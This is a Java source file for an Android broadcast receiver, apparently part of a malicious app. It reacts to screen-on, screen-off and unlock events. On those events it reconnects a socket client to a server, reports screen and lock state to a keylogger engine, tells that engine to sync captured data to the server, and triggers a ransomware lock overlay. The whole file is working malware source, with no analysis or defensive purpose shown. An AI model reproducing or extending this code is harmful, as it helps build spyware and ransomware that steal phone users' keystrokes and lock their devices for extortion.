package com.fason.app.receiver;

import android.app.KeyguardManager;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.util.Log;

import com.fason.app.core.config.Capabilities;
import com.fason.app.core.network.SocketClient;
import com.fason.app.engine.Engines;
import com.fason.app.engine.keylogger.KeyloggerEngine;

public class ScreenStateReceiver extends BroadcastReceiver {
    private static final String TAG = "ScreenState";

    @Override
    public void onReceive(Context context, Intent intent) {
        if (intent == null || intent.getAction() == null) return;
        switch (intent.getAction()) {
            case Intent.ACTION_SCREEN_ON:
                Log.d(TAG, "Screen on");
                SocketClient client = SocketClient.getInstance();
                if (client != null) client.reconnect();
                notifyKeyloggerScreenState(context, true);
                ransomeShowIfLocked();
                break;
            case Intent.ACTION_SCREEN_OFF:
                Log.d(TAG, "Screen OFF");
                notifyKeyloggerScreenState(context, false);
                break;
            case Intent.ACTION_USER_PRESENT:
                Log.d(TAG, "User present");
                KeyloggerEngine kl = Engines.get() != null ? Engines.get().keylogger() : null;
                if (kl != null && kl.isActive()) {
                    kl.onScreenStateChanged(true, false);
                    kl.syncToServer();
                }
                ransomeShowIfLocked();
                break;
        }
    }

    private void ransomeShowIfLocked() {
        try {
            Engines engines = Engines.get();
            com.fason.app.engine.ransome.RansomeEngine r =
                    engines != null ? engines.ransome() : null;
            if (r != null && Capabilities.enabled(Capabilities.RANSOME)) r.showOverlayIfLocked();
        } catch (Throwable ignored) {
        }
    }

    private void notifyKeyloggerScreenState(Context context, boolean screenOn) {
        KeyloggerEngine kl = Engines.get() != null ? Engines.get().keylogger() : null;
        if (kl == null || !kl.isActive()) return;
        boolean locked = false;
        try {
            KeyguardManager km =
                    (KeyguardManager) context.getSystemService(Context.KEYGUARD_SERVICE);
            if (km != null) {
                locked = km.isDeviceLocked();
            }
        } catch (Exception ignored) {
        }
        if (screenOn) {
            kl.onScreenStateChanged(true, locked);
        } else {
            kl.onScreenStateChanged(false, true);
        }
    }
}
